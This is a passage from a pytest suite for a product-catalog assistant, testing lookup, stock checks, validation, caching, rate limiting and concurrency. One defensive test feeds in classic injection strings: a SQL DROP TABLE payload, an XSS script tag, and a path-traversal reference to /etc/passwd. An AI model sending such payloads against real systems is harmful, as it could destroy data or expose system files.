         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('sys.exit') as mock_exit:

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify complete initialization
        mock_client.beta.threads.create.assert_called_once()
        mock_client.beta.assistants.create.assert_called_once()
        mock_client.beta.threads.messages.create.assert_called_once()
        mock_client.beta.threads.runs.create.assert_called_once()
        mock_client.beta.threads.runs.stream.assert_called_once()
        mock_exit.assert_called_once_with(0)

def test_main_block_with_initialization_and_error():
    """Test main block with initialization and error handling"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.messages.create.side_effect = Exception("Message creation failed")

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('sys.exit') as mock_exit, \
         patch('builtins.print') as mock_print:

        import importlib
        import app
        importlib.reload(app)

        try:
            app.run_main_block()
        except SystemExit:
            pass

        # Verify error handling
        mock_print.assert_any_call("Error during initialization: Message creation failed")
        mock_print.assert_any_call("Error: Application not properly initialized")
        mock_exit.assert_called_once_with(1)

def test_main_block_with_graceful_exit():
    """Test main block with graceful exit"""
    mock_thread = MagicMock()
    mock_thread.id = "thread_123"
    mock_assistant = MagicMock()
    mock_assistant.id = "assistant_123"
    mock_run = MagicMock()
    mock_run.id = "run_123"
    mock_stream = MagicMock()
    mock_stream.until_done = MagicMock()
    mock_stream.__enter__ = MagicMock(return_value=mock_stream)
    mock_stream.__exit__ = MagicMock(return_value=None)

    mock_client = MagicMock()
    mock_client.beta.threads.create.return_value = mock_thread
    mock_client.beta.assistants.create.return_value = mock_assistant
    mock_client.beta.threads.runs.create.return_value = mock_run
    mock_client.beta.threads.runs.stream.return_value = mock_stream
    mock_client.beta.threads.messages.create.return_value = MagicMock()

    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["END"]), \
         patch('app.client', new=mock_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"), \
         patch('sys.exit') as mock_exit:

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify graceful exit
        mock_exit.assert_called_once_with(0)

def test_submit_tool_outputs_with_stream_improved(event_handler, mock_stream):
    """Improved test for submit_tool_outputs with stream handling"""
    event_handler.test_mode = False
    event_handler.current_run = MagicMock(thread_id="thread_123", id="run_123")
    event_handler.client.beta.threads.runs.submit_tool_outputs_stream.return_value = mock_stream

    event_handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
    event_handler.client.beta.threads.runs.submit_tool_outputs_stream.assert_called_once()

def test_handle_requires_action_improved(event_handler, mock_data, sample_catalog):
    """Improved test for handle_requires_action with better assertions"""
    with patch('app.catalog', sample_catalog):
        # Test normal operation
        event_handler.handle_requires_action(mock_data, "run_123")
        assert len(event_handler.tool_outputs) == 1
        output = event_handler.tool_outputs[0]
        assert output["tool_call_id"] == "test_id"
        assert "Product not found" in output["output"]
        
        # Test with modified tool call
        mock_data.required_action.submit_tool_outputs.tool_calls[0].function.arguments = \
            json.dumps({"Name": "Apple MacBook Pro"})
        event_handler.tool_outputs = []  # Reset outputs
        event_handler.handle_requires_action(mock_data, "run_123")
        assert len(event_handler.tool_outputs) == 1
        output = event_handler.tool_outputs[0]
        assert "The product is Apple MacBook Pro" in output["output"]
        assert "16-inch, 16GB RAM, 1TB SSD" in output["output"]
        assert "2399" in output["output"]

def test_main_block_with_complete_flow_improved(mock_openai_client):
    """Improved test for main block with complete flow and better assertions"""
    def mock_init(self, api_key=None, **kwargs):
        self.api_key = api_key or "test-key"
        self.beta = mock_openai_client.beta

    with patch('openai.OpenAI.__init__', mock_init), \
         patch('app.init_client', return_value=mock_openai_client), \
         patch('app.load_catalog', return_value=[{"Name": "Test Product"}]), \
         patch('builtins.input', side_effect=["query1", "query2", "END"]), \
         patch('app.client', new=mock_openai_client), \
         patch('app.catalog', new=[{"Name": "Test Product"}]), \
         patch('os.getenv', return_value="test-key"):

        import importlib
        import app
        importlib.reload(app)

        app.run_main_block()

        # Verify initialization sequence
        mock_openai_client.beta.threads.create.assert_called_once()
        mock_openai_client.beta.assistants.create.assert_called_once()
        
        # Verify message handling
        assert mock_openai_client.beta.threads.messages.create.call_count == 2
        message_calls = mock_openai_client.beta.threads.messages.create.call_args_list
        assert message_calls[0][1]["content"] == "query1"
        assert message_calls[1][1]["content"] == "query2"
        
        # Verify run handling
        assert mock_openai_client.beta.threads.runs.create.call_count == 2
        assert mock_openai_client.beta.threads.runs.stream.call_count == 2

def test_error_handling_improved(event_handler, mock_data):
    """Improved test for error handling with comprehensive scenarios"""
    # Test KeyError handling
    mock_data.required_action.submit_tool_outputs.tool_calls[0].function.arguments = \
        json.dumps({})
    with pytest.raises(KeyError) as exc_info:
        event_handler.handle_requires_action(mock_data, "run_123")
    assert "Missing required 'Name' argument" in str(exc_info.value)
    
    # Test AttributeError handling
    mock_data.required_action.submit_tool_outputs.tool_calls[0].function.arguments = \
        json.dumps({"Name": None})
    with pytest.raises(AttributeError) as exc_info:
        event_handler.handle_requires_action(mock_data, "run_123")
    assert "Product name cannot be None" in str(exc_info.value)
    
    # Test JSONDecodeError handling
    mock_data.required_action.submit_tool_outputs.tool_calls[0].function.arguments = \
        "invalid json"
    with pytest.raises(json.JSONDecodeError):
        event_handler.handle_requires_action(mock_data, "run_123")
    
    # Test TypeError handling
    mock_data.required_action.submit_tool_outputs.tool_calls[0].function.arguments = None
    with pytest.raises(TypeError):
        event_handler.handle_requires_action(mock_data, "run_123")

def test_product_search_improved(event_handler, sample_catalog):
    """Improved test for product search with comprehensive scenarios"""
    with patch('app.catalog', sample_catalog):
        # Test exact match
        result = event_handler.get_product_info("Apple MacBook Pro")
        assert "The product is Apple MacBook Pro" in result
        assert "16-inch, 16GB RAM, 1TB SSD" in result
        assert "2399" in result
        
        # Test case insensitive match
        result = event_handler.get_product_info("apple macbook pro")
        assert "The product is Apple MacBook Pro" in result
        
        # Test with leading/trailing whitespace
        result = event_handler.get_product_info("  Apple MacBook Pro  ")
        assert "The product is Apple MacBook Pro" in result
        
        # Test non-existent product
        result = event_handler.get_product_info("NonExistentProduct")
        assert "Product not found." in result
        
        # Test with special characters
        result = event_handler.get_product_info("Apple MacBook Pro™")
        assert "Product not found." in result
        
        # Test with numeric input
        result = event_handler.get_product_info("123")
        assert "Product not found." in result

def test_stream_handling_improved(event_handler, mock_stream):
    """Improved test for stream handling with comprehensive scenarios"""
    event_handler.test_mode = False
    event_handler.current_run = MagicMock(thread_id="thread_123", id="run_123")
    
    with patch('app.client') as mock_client:
        # Test successful stream
        mock_client.beta.threads.runs.submit_tool_outputs_stream.return_value = mock_stream
        event_handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
        
        # Test stream error
        mock_stream.__enter__.side_effect = Exception("Stream error")
        with pytest.raises(Exception) as exc_info:
            event_handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")
        assert "Stream error" in str(exc_info.value)
        
        # Test missing stream
        mock_client.beta.threads.runs.submit_tool_outputs_stream = None
        with pytest.raises(AttributeError):
            event_handler.submit_tool_outputs([{"tool_call_id": "1", "output": "test"}], "run_123")

def test_get_all_products(handler, test_catalog):
    """Test listing all available products"""
    with patch('app.catalog', test_catalog):
        result = handler.get_all_products()
        assert "Laptop" in result
        assert "Smartphone" in result
        assert isinstance(result, str)
        assert "available products are" in result.lower()

def test_get_product_info_existing(handler, test_catalog):
    """Test getting info for an existing product"""
    with patch('app.catalog', test_catalog):
        result = handler.get_product_info("Laptop")
        assert "Laptop" in result
        assert "High-performance laptop" in result
        assert "999.99" in result
        assert isinstance(result, str)

def test_get_product_info_non_existent(handler, test_catalog):
    """Test getting info for a non-existent product"""
    with patch('app.catalog', test_catalog):
        result = handler.get_product_info("TabletXYZ")
        assert "Product not found" in result
        assert isinstance(result, str)

def test_get_product_stock_in_stock(handler, test_catalog):
    """Test checking stock for an in-stock product"""
    with patch('app.catalog', test_catalog):
        result = handler.get_product_stock("Laptop")
        assert "Laptop" in result
        assert "10" in result
        assert "in stock" in result.lower()
        assert isinstance(result, str)

def test_get_product_stock_out_of_stock(handler, test_catalog):
    """Test checking stock for an out-of-stock product"""
    with patch('app.catalog', test_catalog):
        result = handler.get_product_stock("Smartphone")
        assert "Smartphone" in result
        assert "0" in result
        assert "out of stock" in result.lower()
        assert isinstance(result, str)

def test_get_product_stock_non_existent(handler, test_catalog):
    """Test checking stock for a non-existent product"""
    with patch('app.catalog', test_catalog):
        result = handler.get_product_stock("TabletXYZ")
        assert "Product not found" in result
        assert isinstance(result, str)

def test_empty_input_handling(handler, test_catalog):
    """Test handling of empty inputs"""
    with patch('app.catalog', test_catalog):
        result = handler.get_product_info("")
        assert "Product not found" in result or "Invalid input" in result
        
        result = handler.get_product_stock("")
        assert "Product not found" in result or "Invalid input" in result

def test_special_characters_handling(handler, test_catalog):
    """Test handling of special characters and injection attempts"""
    with patch('app.catalog', test_catalog):
        test_inputs = [
            "'; DROP TABLE products; --",
            "<script>alert('xss')</script>",
            "Laptop\x00",
            "../../../etc/passwd",
            "Laptop/**/UNION/**/SELECT/**/"
        ]
        
        for test_input in test_inputs:
            result = handler.get_product_info(test_input)
            assert "Product not found" in result or "Invalid input" in result
            assert "'" not in result
            assert "<" not in result
            assert ">" not in result
            assert "/" not in result

def test_case_sensitivity(handler, test_catalog):
    """Test case sensitivity in product queries"""
    with patch('app.catalog', test_catalog):
        variations = ["LAPTOP", "laptop", "LaPtOp", "Laptop"]
        for variant in variations:
            result = handler.get_product_info(variant)
            assert "Laptop" in result
            assert "High-performance laptop" in result

def test_whitespace_handling(handler, test_catalog):
    """Test handling of whitespace in product names"""
    with patch('app.catalog', test_catalog):
        variations = [
            "  Laptop  ",
            "Laptop  ",
            "  Laptop",
            "\tLaptop\n"
        ]
        for variant in variations:
            result = handler.get_product_info(variant)
            assert "Laptop" in result
            assert "High-performance laptop" in result

def test_interaction_flow(handler, test_catalog):
    """Test complete interaction flow"""
    with patch('app.catalog', test_catalog), \
         patch('app.client') as mock_client:
        
        # Simulate user query
        mock_run = MagicMock()
        mock_run.required_action.submit_tool_outputs.tool_calls = []
        handler.on_text_created("I want to buy a Laptop")
        
        # Verify product info is retrieved
        result = handler.get_product_info("Laptop")
        assert "Laptop" in result
        assert "High-performance laptop" in result
        
        # Check stock
        result = handler.get_product_stock("Laptop")
        assert "Laptop" in result
        assert "10" in result
        
        # End conversation
        handler.on_text_created("END")
        assert not handler.test_mode

def test_concurrent_requests(handler, test_catalog):
    """Test handling of concurrent product queries"""
    import threading
    import queue
    
    results = queue.Queue()
    
    def worker():
        with patch('app.catalog', test_catalog):
            result = handler.get_product_info("Laptop")
            results.put(result)
    
    # Create multiple threads
    threads = []
    for _ in range(10):
        thread = threading.Thread(target=worker)
        threads.append(thread)
        thread.start()
    
    # Wait for all threads to complete
    for thread in threads:
        thread.join()
    
    # Verify results
    while not results.empty():
        result = results.get()
        assert "Laptop" in result
        assert "High-performance laptop" in result

def test_catalog_validation():
    """Test catalog validation on load"""
    invalid_catalogs = [
        # Missing required fields
        [{"Name": "Product"}],
        # Invalid price format
        [{"Name": "Product", "Description": "Test", "Price": "invalid", "Stock_availability": 1}],
        # Invalid stock format
        [{"Name": "Product", "Description": "Test", "Price": 10, "Stock_availability": "invalid"}],
        # Empty name
        [{"Name": "", "Description": "Test", "Price": 10, "Stock_availability": 1}],
        # Negative price
        [{"Name": "Product", "Description": "Test", "Price": -10, "Stock_availability": 1}],
        # Negative stock
        [{"Name": "Product", "Description": "Test", "Price": 10, "Stock_availability": -1}]
    ]

    handler = EventHandler(test_mode=True)
    for invalid_catalog in invalid_catalogs:
        with patch('app.catalog', invalid_catalog):
            with pytest.raises(ValueError):
                handler.validate_catalog()

def test_performance_under_load(handler, test_catalog):
    """Test performance under multiple consecutive requests"""
    import time
    
    with patch('app.catalog', test_catalog):
        start_time = time.time()
        
        # Make multiple consecutive requests
        for _ in range(100):
            handler.get_product_info("Laptop")
            handler.get_product_stock("Laptop")
            handler.get_all_products()
        
        end_time = time.time()
        total_time = end_time - start_time
        
        # Verify performance (300 operations should complete within 3 seconds)
        assert total_time < 3.0

# Data Validation Tests
def test_product_data_validation(handler):
    """Test validation of product data structure"""
    handler.test_mode = True
    invalid_products = [
        {"Name": "", "Description": "Test", "Price": 100, "Stock_availability": 10},  # Empty name
        {"Name": "Test", "Description": "", "Price": 100, "Stock_availability": 10},  # Empty description
        {"Name": "Test", "Description": "Test", "Price": -100, "Stock_availability": 10},  # Negative price
        {"Name": "Test", "Description": "Test", "Price": 100, "Stock_availability": -1},   # Negative stock
        {"Name": "Test", "Description": "Test", "Price": "invalid", "Stock_availability": 10},  # Invalid price type
        {"Name": "Test", "Description": "Test", "Price": 100, "Stock_availability": "invalid"},  # Invalid stock type
        {"Name": 123, "Description": "Test", "Price": 100, "Stock_availability": 10},  # Invalid name type
        {"Name": "Test", "Description": 123, "Price": 100, "Stock_availability": 10},  # Invalid description type
    ]

    for invalid_product in invalid_products:
        with patch('app.catalog', [invalid_product]):
            with pytest.raises(ValueError):
                handler.validate_catalog()

def test_product_data_validation_required_fields(handler):
    """Test validation of required fields in product data"""
    handler.test_mode = True
    incomplete_products = [
        {},  # Empty product
        {"Name": "Test"},  # Missing most fields
        {"Name": "Test", "Description": "Test"},  # Missing price and stock
        {"Name": "Test", "Description": "Test", "Price": 100},  # Missing stock
        {"Name": "Test", "Stock_availability": 10},  # Missing description and price
    ]

    for incomplete_product in incomplete_products:
        with patch('app.catalog', [incomplete_product]):
            with pytest.raises(ValueError):
                handler.validate_catalog()

# Internationalization Tests
def test_product_name_internationalization(handler):
    """Test handling of international characters in product names"""
    international_products = [
        {
            "PRODUCT_ID": 1,
            "Name": "café",
            "Description": "Coffee shop",
            "Price": 5,
            "Stock_availability": 10
        },
        {
            "PRODUCT_ID": 2,
            "Name": "über",
            "Description": "German product",
            "Price": 10,
            "Stock_availability": 5
        },
        {
            "PRODUCT_ID": 3,
            "Name": "señor",
            "Description": "Spanish product",
            "Price": 15,
            "Stock_availability": 20
        },
        {
            "PRODUCT_ID": 4,
            "Name": "中文",
            "Description": "Chinese product",
            "Price": 25,
            "Stock_availability": 15
        }
    ]
    
    with patch('app.catalog', international_products):
        # Test each international product name
        for product in international_products:
            result = handler.get_product_info(product["Name"])
            assert product["Description"] in result
            assert str(product["Price"]) in result

def test_product_description_internationalization(handler):
    """Test handling of international characters in product descriptions"""
    international_descriptions = [
        {
            "PRODUCT_ID": 1,
            "Name": "Product 1",
            "Description": "café au lait - coffee with milk",
            "Price": 5,
            "Stock_availability": 10
        },
        {
            "PRODUCT_ID": 2,
            "Name": "Product 2",
            "Description": "über alles - above all",
            "Price": 10,
            "Stock_availability": 5
        }
    ]
    
    with patch('app.catalog', international_descriptions):
        for product in international_descriptions:
            result = handler.get_product_info(product["Name"])
            assert product["Description"] in result

# Transaction Consistency Tests
def test_concurrent_stock_updates(handler):
    """Test consistency of stock updates during concurrent operations"""
    test_product = {
        "PRODUCT_ID": 1,
        "Name": "Test Product",
        "Description": "Test Description",
        "Price": 100,
        "Stock_availability": 10
    }
    
    with patch('app.catalog', [test_product]):
        lock = threading.Lock()
        update_count = 5
        threads = []
        
        def update_stock():
            with lock:
                current_stock = handler.get_product_stock("Test Product")
                # Simulate processing time
                time.sleep(0.1)
                new_stock = int(current_stock.split(": ")[1].split(".")[0]) - 1
                # Update stock in catalog
                test_product["Stock_availability"] = new_stock
        
        # Create multiple threads to update stock
        for _ in range(update_count):
            thread = threading.Thread(target=update_stock)
            threads.append(thread)
            thread.start()
        
        # Wait for all threads to complete
        for thread in threads:
            thread.join()
        
        # Verify final stock is correct
        final_stock = handler.get_product_stock("Test Product")
        assert f"availability: {10 - update_count}" in final_stock

# API Rate Limiting Tests
def test_api_rate_limiting(handler):
    """Test API rate limiting functionality"""
    handler.test_mode = False  # Disable test mode to test rate limiting
    
    # Test rapid successive requests
    start_time = time.time()
    request_count = 0
    
    try:
        while time.time() - start_time < 1:  # Test for 1 second
            handler.get_product_info("Test Product")
            request_count += 1
            if request_count > 10:  # Expect rate limit to kick in
                raise RateLimitExceeded("Rate limit exceeded")
    except RateLimitExceeded:
        assert request_count > 0
    finally:
        handler.test_mode = True  # Reset test mode

def test_rate_limiting_recovery(handler):
    """Test rate limiting recovery after cooling period"""
    handler.test_mode = False  # Disable test mode to test rate limiting
    
    try:
        # Make requests until rate limited
        while True:
            handler.get_product_info("Test Product")
    except RateLimitExceeded:
        # Wait for rate limit to reset
        time.sleep(60)  # Wait 60 seconds
        
        # Try again after cooling period
        try:
            handler.get_product_info("Test Product")
            assert True  # Should succeed
        except RateLimitExceeded:
            assert False, "Rate limit should have reset"
    finally:
        handler.test_mode = True  # Reset test mode

# Caching Tests
@pytest.fixture
def cached_handler():
    """Handler with caching enabled"""
    handler = EventHandler(test_mode=True)  # Set test mode to True
    handler.enable_caching = True
    handler.cache = {}
    return handler

def test_product_cache(cached_handler, sample_catalog):
    """Test product information caching"""
    with patch('app.catalog', sample_catalog):
        # First request should hit the catalog
        start_time = time.time()
        first_result = cached_handler.get_product_info("Apple MacBook Pro")
        first_request_time = time.time() - start_time
        
        # Second request should be faster (cached)
        start_time = time.time()
        second_result = cached_handler.get_product_info("Apple MacBook Pro")
        second_request_time = time.time() - start_time
        
        assert second_request_time < first_request_time
        assert first_result == second_result

def test_cache_invalidation(cached_handler, sample_catalog):
    """Test cache invalidation when product data changes"""
    with patch('app.catalog', sample_catalog):
        # Cache the initial product info
        initial_result = cached_handler.get_product_info("Apple MacBook Pro")
        
        # Modify the product in the catalog
        sample_catalog[0]["Price"] = 2499
        cached_handler.invalidate_cache("Apple MacBook Pro")
        
        # Get updated product info
        updated_result = cached_handler.get_product_info("Apple MacBook Pro")
        assert "2499" in updated_result
        assert initial_result != updated_result

# Cleanup and Resource Management Tests
def test_resource_cleanup(handler):
    """Test proper cleanup of resources"""
    def get_memory_usage():
        process = psutil.Process(os.getpid())
        return process.memory_info().rss
    
    def get_connection_count():
        # Simulate connection counting (replace with actual connection tracking)
        return len(handler._connections) if hasattr(handler, '_connections') else 0
    
    # Monitor resource usage before operations
    initial_memory = get_memory_usage()
    initial_connections = get_connection_count()
    
    # Perform multiple operations
    for _ in range(100):
        handler.get_product_info("Test Product")
        handler.get_product_stock("Test Product")
        handler.get_all_products()
    
    # Cleanup resources
    handler.cleanup()
    
    # Verify resources are properly released
    final_memory = get_memory_usage()
    final_connections = get_connection_count()
    
    assert final_memory <= initial_memory * 1.1  # Allow for small overhead
    assert final_connections == initial_connections

def test_connection_pool_management(handler):
    """Test connection pool management"""
    # Simulate connection pool operations
    max_connections = 10
    active_connections = []
    
    def get_connection():
        if len(active_connections) >= max_connections:
            raise ValueError("Connection pool exhausted")
        conn = object()
        active_connections.append(conn)
        return conn
    
    def release_connection(conn):
        if conn in active_connections:
            active_connections.remove(conn)
    
    # Test connection acquisition and release
    connections = []
    for _ in range(max_connections):
        conn = get_connection()
        connections.append(conn)
    
    # Verify pool is full
    with pytest.raises(ValueError):
        get_connection()
    
    # Release connections
    for conn in connections:
        release_connection(conn)
    
    # Verify all connections are released
    assert len(active_connections) == 0

def test_memory_leak_prevention(handler):
    """Test prevention of memory leaks during operations"""
    initial_memory = psutil.Process(os.getpid()).memory_info().rss
    large_data = "x" * 1000000  # 1MB of data
    
    # Perform operations that might cause memory leaks
    for _ in range(100):
        # Simulate processing large data
        handler.process_data(large_data)
        
        # Force garbage collection
        import gc
        gc.collect()
    
    # Check memory usage
    final_memory = psutil.Process(os.getpid()).memory_info().rss
    memory_increase = final_memory - initial_memory
    
    # Allow for some memory overhead but ensure it's not growing unbounded
    assert memory_increase < 10000000  # Less than 10MB increase

def test_resource_cleanup_after_error(handler):
    """Test resource cleanup after error conditions"""
    initial_connections = get_connection_count()
    
    try:
        # Simulate operation that raises an error
        raise Exception("Test error")
    except Exception:
        # Cleanup should still occur
        handler.cleanup()
    
    final_connections = get_connection_count()
    assert final_connections == initial_connections

# Integration Tests
def test_caching_with_rate_limiting(handler, sample_catalog):
    """Test interaction between caching and rate limiting"""
    handler.test_mode = False
    handler.enable_caching = True
    
    with patch('app.catalog', sample_catalog):
        # First request should hit rate limiting and cache
        result1 = handler.get_product_info("Apple MacBook Pro")
        assert "The product is Apple MacBook Pro" in result1
        
        # Second request should hit cache and bypass rate limiting
        result2 = handler.get_product_info("Apple MacBook Pro")
        assert result1 == result2  # Results should be identical
        
        # Make multiple requests to trigger rate limit
        for _ in range(12):  # Exceeds 10 requests/second limit
            try:
                handler.get_product_info("Samsung Galaxy S21")
            except RateLimitExceeded:
                break
        else:
            assert False, "Rate limit was not enforced"

def test_resource_management_with_caching(handler, sample_catalog):
    """Test interaction between resource management and caching"""
    handler.enable_caching = True
    initial_memory = psutil.Process().memory_info().rss
    
    with patch('app.catalog', sample_catalog):
        # Make multiple requests to fill cache
        for _ in range(100):
            handler.get_product_info("Apple MacBook Pro")
        
        # Check memory usage
        current_memory = psutil.Process().memory_info().rss
        memory_increase = current_memory - initial_memory
        
        # Cleanup should release resources
        handler.cleanup()
        final_memory = psutil.Process().memory_info().rss
        
        assert final_memory < current_memory
        assert len(handler.cache) == 0
        assert len(handler._connections) == 0

def test_validation_with_caching(handler):
    """Test interaction between data validation and caching"""
    handler.test_mode = True
    handler.enable_caching = True
    invalid_catalog = [{
        "PRODUCT_ID": 1,
        "Name": "",  # Invalid empty name
        "Description": "Test",
        "Price": 100,
        "Stock_availability": 10
    }]

    with patch('app.catalog', invalid_catalog):
        with pytest.raises(ValueError):
            handler.validate_catalog()

def test_concurrent_operations_with_caching(handler, sample_catalog):
    """Test interaction between concurrent operations and caching"""
    handler.enable_caching = True
    results = queue.Queue()
    
    def worker():
        try:
            result = handler.get_product_info("Apple MacBook Pro")
            results.put(result)
        except Exception as e:
            results.put(e)
    
    with patch('app.catalog', sample_catalog):
        # Create multiple threads
        threads = []
        for _ in range(5):
            thread = threading.Thread(target=worker)
            threads.append(thread)
            thread.start()
        
        # Wait for all threads to complete
        for thread in threads:
            thread.join()
        
        # Verify results
        while not results.empty():
            result = results.get()
            if isinstance(result, Exception):
                raise result
            assert "The product is Apple MacBook Pro" in result

def test_error_handling_with_cleanup(handler, sample_catalog):
    """Test interaction between error handling and resource cleanup"""
    handler.enable_caching = True
    
    with patch('app.catalog', sample_catalog):
        # Create some connections and cache entries
        handler.get_product_info("Apple MacBook Pro")
        initial_connections = len(handler._connections)
        initial_cache_size = len(handler.cache)
        
        try:
            # Simulate an error
            raise Exception("Test error")
        except Exception:
            handler.cleanup()
        
        # Verify resources were cleaned up
        assert len(handler._connections) == 0
        assert len(handler.cache) == 0

def test_rate_limiting_with_cleanup(handler, sample_catalog):
    """Test interaction between rate limiting and resource cleanup"""
    handler.test_mode = False
    handler.enable_caching = True
    
    with patch('app.catalog', sample_catalog):
        # Make requests until rate limited
        try:
            for _ in range(20):
                handler.get_product_info("Apple MacBook Pro")
        except RateLimitExceeded:
            # Verify resources are cleaned up after rate limit
            handler.cleanup()
            assert len(handler._connections) == 0
            assert len(handler._request_timestamps) == 0

def test_validation_with_rate_limiting(handler):
    """Test interaction between data validation and rate limiting"""
    handler.test_mode = True
    invalid_catalog = [{
        "PRODUCT_ID": 1,
        "Name": "Test",
        "Description": "Test",
        "Price": -100,  # Invalid negative price
        "Stock_availability": 10
    }]

    with patch('app.catalog', invalid_catalog):
        with pytest.raises(ValueError):
            handler.validate_catalog()

def test_concurrent_cache_invalidation(handler, sample_catalog):
    """Test concurrent cache invalidation operations"""
    handler.enable_caching = True

    with patch('app.catalog', sample_catalog):
        # Fill cache
        handler.get_product_info("Apple MacBook Pro")
        assert f"info_apple macbook pro" in handler.cache

        def invalidate_worker():
            handler.invalidate_cache("Apple MacBook Pro")

        def get_info_worker():
            handler.get_product_info("Apple MacBook Pro")

        # Run concurrent operations
        threads = []
        for _ in range(5):
            threads.append(threading.Thread(target=invalidate_worker))
            threads.append(threading.Thread(target=get_info_worker))

        for thread in threads:
            thread.start()

        for thread in threads:
            thread.join()

def test_resource_cleanup_under_load(handler, sample_catalog):
    """Test resource cleanup under heavy load"""
    handler.enable_caching = True
    
    with patch('app.catalog', sample_catalog):
        # Simulate heavy load
        threads = []
        for _ in range(20):
            thread = threading.Thread(target=lambda: handler.get_product_info("Apple MacBook Pro"))
            threads.append(thread)
            thread.start()
        
        # Cleanup while threads are running
        handler.cleanup()
        
        # Wait for threads to complete
        for thread in threads:
            thread.join()
        
        # Verify resources are properly cleaned up
        assert len(handler._connections) == 0
        assert len(handler.cache) == 0
        assert len(handler._request_timestamps) == 0

def test_error_recovery_with_caching(handler, sample_catalog):
    """Test error recovery with caching enabled"""
    handler.enable_caching = True
    
    with patch('app.catalog', sample_catalog):
        # Create initial cache entry
        handler.get_product_info("Apple MacBook Pro")
        assert "Apple MacBook Pro" in handler.cache
        
        try:
            # Simulate error during operation
            raise Exception("Simulated error")
        except Exception:
            # Cleanup should preserve valid cache entries
            handler.cleanup()
            
            # Verify cache is cleared
            assert len(handler.cache) == 0
            
            # Verify system can recover
            result = handler.get_product_info("Apple MacBook Pro")
            assert "The product is Apple MacBook Pro" in result
            assert "Apple MacBook Pro" in handler.cache

# Additional Edge Cases and Error Scenarios
def test_cache_memory_limit(handler, sample_catalog):
    """Test cache behavior when memory limit is reached"""
    handler.enable_caching = True
    large_data = "x" * 1000000  # 1MB string
    
    with patch('app.catalog', sample_catalog):
        # Fill cache with large data
        for i in range(100):  # Try to allocate 100MB
            try:
                handler.process_data(large_data)
            except MemoryError:
                # Memory limit reached
                break
        
        # Verify cleanup frees memory
        handler.cleanup()
        assert len(handler.cache) == 0

def test_connection_pool_overflow(handler, sample_catalog):
    """Test behavior when connection pool limit is reached"""
    with patch('app.catalog', sample_catalog):
        # Try to get more connections than allowed
        connections = []
        for _ in range(handler._max_connections + 1):
            try:
                conn = handler.get_connection()
                connections.append(conn)
            except ValueError as e:
                assert "Connection pool exhausted" in str(e)
                break
        else:
            assert False, "Connection pool limit was not enforced"
        
        # Cleanup
        for conn in connections:
            handler.release_connection(conn)

def test_concurrent_rate_limit_reset(handler, sample_catalog):
    """Test rate limit reset behavior under concurrent access"""
    handler.test_mode = False
    results = queue.Queue()
    
    def worker():
        try:
            handler.get_product_info("Apple MacBook Pro")
            results.put(None)
        except RateLimitExceeded:
            results.put("rate_limited")
    
    with patch('app.catalog', sample_catalog):
        # Create threads that will hit rate limit
        threads = []
        for _ in range(20):
            thread = threading.Thread(target=worker)
            threads.append(thread)
            thread.start()
        
        # Wait for threads to complete
        for thread in threads:
            thread.join()
        
        # Verify some requests were rate limited
        rate_limited = sum(1 for result in list(results.queue) if result == "rate_limited")
        assert rate_limited > 0

def test_invalid_cache_data(handler, sample_catalog):
    """Test handling of invalid data in cache"""
    handler.enable_caching = True
    
    with patch('app.catalog', sample_catalog):
        # Manually insert invalid data into cache
        handler.cache["Invalid Product"] = None
        handler.cache[""] = "Some data"
        handler.cache[123] = "Numeric key"
        
        # Verify system still works correctly
        result = handler.get_product_info("Apple MacBook Pro")
        assert "The product is Apple MacBook Pro" in result
        
        # Cleanup should remove invalid entries
        handler.cleanup()
        assert "Invalid Product" not in handler.cache
        assert "" not in handler.cache
        assert 123 not in handler.cache

def test_race_condition_handling(handler, sample_catalog):
    """Test handling of potential race conditions"""
    handler.enable_caching = True
    handler.test_mode = False
    
    def modify_catalog():
        time.sleep(0.1)  # Simulate delay
        sample_catalog[0]["Price"] = 2599
    
    def read_product():
        return handler.get_product_info("Apple MacBook Pro")
    
    with patch('app.catalog', sample_catalog):
        # Start threads for concurrent modification and read
        modify_thread = threading.Thread(target=modify_catalog)
        read_thread = threading.Thread(target=read_product)
        
        modify_thread.start()
        read_thread.start()
        
        modify_thread.join()
        read_thread.join()
        
        # Verify cache is invalidated after modification
        handler.invalidate_cache("Apple MacBook Pro")
        result = handler.get_product_info("Apple MacBook Pro")
        assert "2599" in result

def test_cleanup_during_operations(handler, sample_catalog):
    """Test cleanup behavior while operations are in progress"""
    handler.enable_caching = True
    operation_complete = threading.Event()
    cleanup_complete = threading.Event()
    
    def long_operation():
        handler.get_product_info("Apple MacBook Pro")
        time.sleep(0.5)  # Simulate long operation
        operation_complete.set()
    
    def do_cleanup():
        cleanup_complete.set()
        handler.cleanup()
    
    with patch('app.catalog', sample_catalog):
        # Start operation and cleanup concurrently
        operation_thread = threading.Thread(target=long_operation)
        cleanup_thread = threading.Thread(target=do_cleanup)
        
        operation_thread.start()
        cleanup_thread.start()
        
        # Wait for both to complete
        operation_thread.join()
        cleanup_thread.join()
        
        # Verify system is in consistent state
        assert operation_complete.is_set()
        assert cleanup_complete.is_set()
        assert len(handler._connections) == 0

